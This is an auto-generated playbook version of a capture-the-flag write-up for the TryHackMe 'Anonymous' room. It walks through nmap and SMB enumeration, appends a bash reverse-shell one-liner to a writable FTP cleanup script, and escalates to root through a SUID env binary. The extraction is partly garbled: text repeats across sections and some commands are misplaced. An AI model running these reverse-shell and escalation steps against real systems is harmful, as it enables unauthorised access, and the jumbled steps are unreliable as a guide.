# Anonymous

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-988C0444F9948CE9`
> Repository: xnomas/TryHackMe-Writeups
> Original path: anonymous/README.md
> Source: https://github.com/xnomas/TryHackMe-Writeups/blob/32b0e52657a746cd5ceeb229f0b1c4faa27e68b1/anonymous/README.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Use nmap nmap -sC -sV -vv -oN nmap.txt -p- IP Answer: 4 Ports open:

## Concept

Use nmap nmap -sC -sV -vv -oN nmap.txt -p- IP Answer: 4 Ports open:

## Objective

Reproduce the documented solution for Anonymous and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumerate the machine. How many ports are open?
- What service is running on ports 139 and 445?
- Files got:
- smb-enum-shares

## Tools

nmap, wget, netcat, python, file, smbclient

## Phases

### enumeration: Enumerate the machine.  How many ports are open?

Use nmap nmap -sC -sV -vv -oN nmap.txt -p- IP Answer: 4 Ports open:

Documented artifact:
21
22
445
139

### analysis: What service is running on ports 139 and 445?

View the nmap output: cat nmap.txt Answer: smb

**Expected:** 139/tcp open  netbios-ssn syn-ack ttl 63 Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn syn-ack ttl 63 Samba smbd 4.7.6-Ubuntu (workgroup: WORKGROUP)

### analysis: Files got:

At first glace, nothing good.

**Expected:** clean.sh 
removed_files.log  
to_do.txt

### enumeration: smb-enum-shares

Became desperate, so I tried this.

```bash
nmap --script smb-enum-shares -p 445,139 {target_ip}
Starting Nmap 7.80 ( https://nmap.org ) at 2021-01-02 16:36 EST
Nmap scan report for {target_ip}
Host is up (0.048s latency).

PORT    STATE SERVICE
139/tcp open  netbios-ssn
445/tcp open  microsoft-ds

Host script results:
| smb-enum-shares:
|   account_used: guest
|   \\{target_ip}\IPC$:
|     Type: STYPE_IPC_HIDDEN
|     Comment: IPC Service (anonymous server (Samba, Ubuntu))
|     Users: 1
|     Max Users: 
|     Path: C:\tmp
|     Anonymous access: READ/WRITE
|     Current user access: READ/WRITE
|   \\{target_ip}\pics:
|     Type: STYPE_DISKTREE
|     Comment: My SMB Share Directory for Pics
|     Users: 0
|     Max Users: 
|     Path: C:\home\namelessone\pics
|     Anonymous access: READ
|     Current user access: READ
|   \\{target_ip}\print$:
|     Type: STYPE_DISKTREE
|     Comment: Printer Drivers
|     Users: 0
|     Max Users: 
|     Path: C:\var\lib\samba\printers
|     Anonymous access: 
|_    Current user access:
```

### analysis: Answer

pics smbclient //IP/pics -U " "%" " and we get a list:

**Expected:** corgo2.jpg
puppos.jpg

### flag_recovery: user.txt

take what I said back, we could use clean.sh to get a reverse shell from I appended this to file in ftp using append clean.sh run nc -lvnp 8888 in another tab and we are good to go! Then just cat the user flag.

```bash
tmp_files=0
echo $tmp_files
if [ $tmp_files=0 ]
then
        echo "Running cleanup script:  nothing to delete" >> /var/ftp/scripts/removed_files.log
else
    for LINE in $tmp_files; do
        rm -rf /tmp/$LINE && echo "$(date) | Removed file /tmp/$LINE" >> /var/ftp/scripts/removed_files.log;done
fi
```

### flag_recovery: user.txt (command 2)

take what I said back, we could use clean.sh to get a reverse shell from I appended this to file in ftp using append clean.sh run nc -lvnp 8888 in another tab and we are good to go! Then just cat the user flag.

```bash
bash -i >& /dev/tcp/{target_ip}/8888 0>&1;
```

### privilege_escalation: Escalation

running id the user is in groups 4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),108(lxd) but we dont know the sudo password. Lets run find for suid binaries Now.... After linpeas finished, I realized that it found SUID binaries, that I overlooked in find. Especially env. run The root flag is in the /root/ directory

```bash
find / -type f -user root -perm /4000 2>/dev/null
```

**Expected:** env /bin/bash -p

### privilege_escalation: Escalation (command 2)

running id the user is in groups 4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),108(lxd) but we dont know the sudo password. Lets run find for suid binaries Now.... After linpeas finished, I realized that it found SUID binaries, that I overlooked in find. Especially env. run The root flag is in the /root/ directory

```bash
python3 -m http.server --bind LHOST_IP 9999
```

**Expected:** env /bin/bash -p

## Source

- Repository: `xnomas/TryHackMe-Writeups`
- Path: `anonymous/README.md`
- Commit: `32b0e52657a746cd5ceeb229f0b1c4faa27e68b1`
- URL: https://github.com/xnomas/TryHackMe-Writeups/blob/32b0e52657a746cd5ceeb229f0b1c4faa27e68b1/anonymous/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
